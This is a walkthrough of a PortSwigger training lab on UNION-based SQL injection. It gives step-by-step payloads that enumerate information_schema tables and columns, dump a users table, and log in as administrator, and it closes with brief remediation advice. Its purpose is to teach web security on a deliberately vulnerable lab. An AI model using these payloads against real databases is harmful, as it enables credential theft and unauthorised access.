# Lab: SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [SQL injection attack, listing the database contents on non-Oracle databases](https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle)

## Overview

The product category filter is vulnerable to SQL injection on a non-Oracle database. By querying `information_schema`, an attacker can enumerate all tables and columns, then dump the users table to retrieve the administrator's credentials.

## Key Concepts

- **`information_schema`:** A standard SQL metadata schema available on PostgreSQL, MySQL, and MSSQL (not Oracle) that lists all tables and columns.
- **Multi-step enumeration:** First find the users table name, then find the column names, then dump credentials.

## Attack Flow

### Step 1 — Find the number of columns

```
' UNION SELECT NULL,NULL--
```
No error → 2 columns, both accept text.

### Step 2 — List all table names

```
' UNION SELECT table_name,NULL FROM information_schema.tables--
```

Find the table that holds users (e.g. `users_abcdef`).

### Step 3 — List columns in the users table

```
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_abcdef'--
```

Find username and password column names (e.g. `username_xyz`, `password_xyz`).

### Step 4 — Dump credentials

```
' UNION SELECT username_xyz,password_xyz FROM users_abcdef--
```

Retrieve `administrator`'s password.

### Step 5 — Log in and solve

Log in at `/login` as `administrator` with the retrieved password — lab solved.

## Remediation

- Use parameterised queries.
- Restrict database user privileges — the app account should not have access to `information_schema`.
